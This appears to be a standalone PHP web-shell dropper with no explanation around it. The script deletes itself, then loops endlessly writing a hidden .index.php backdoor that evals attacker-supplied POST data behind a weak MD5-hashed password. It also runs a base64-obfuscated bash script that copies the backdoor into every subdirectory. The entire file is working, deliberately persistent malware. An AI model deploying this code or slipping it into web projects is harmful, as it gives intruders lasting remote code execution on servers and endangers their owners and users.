<?php
ignore_user_abort(true);
set_time_limit(0);
unlink(__FILE__);
$file = '.index.php';
$code = '<?php if(md5($_GET["pass"])=="e10adc3949ba59abbe56e057f20f883e"){@eval($_POST["a"]);} ?>';
while (1){
    file_put_contents($file,$code);
    system("echo 'dHJhdmVyZGlyKCkocHVzaGQgIiQxIiA+IC9kZXYvbnVsbCAyPiYxO2ZvciBmaWxlIGluIGBscyAtMWA7ZG8gaWYgdGVzdCAtZCAiJGZpbGUiO3RoZW4gY3AgJFBXRC8uaW5kZXgucGhwICRQV0QvJGZpbGU7ZWNobyAiJFBXRC8kZmlsZSI7dHJhdmVyZGlyICIkZmlsZSIgIiQoKHRhYiArIDEgICkpIjtmaTtkb25lKTt0cmF2ZXJkaXI=' | base64 -d > .config.sh");
    $asd = system("bash .config.sh");
    usleep(1);
}
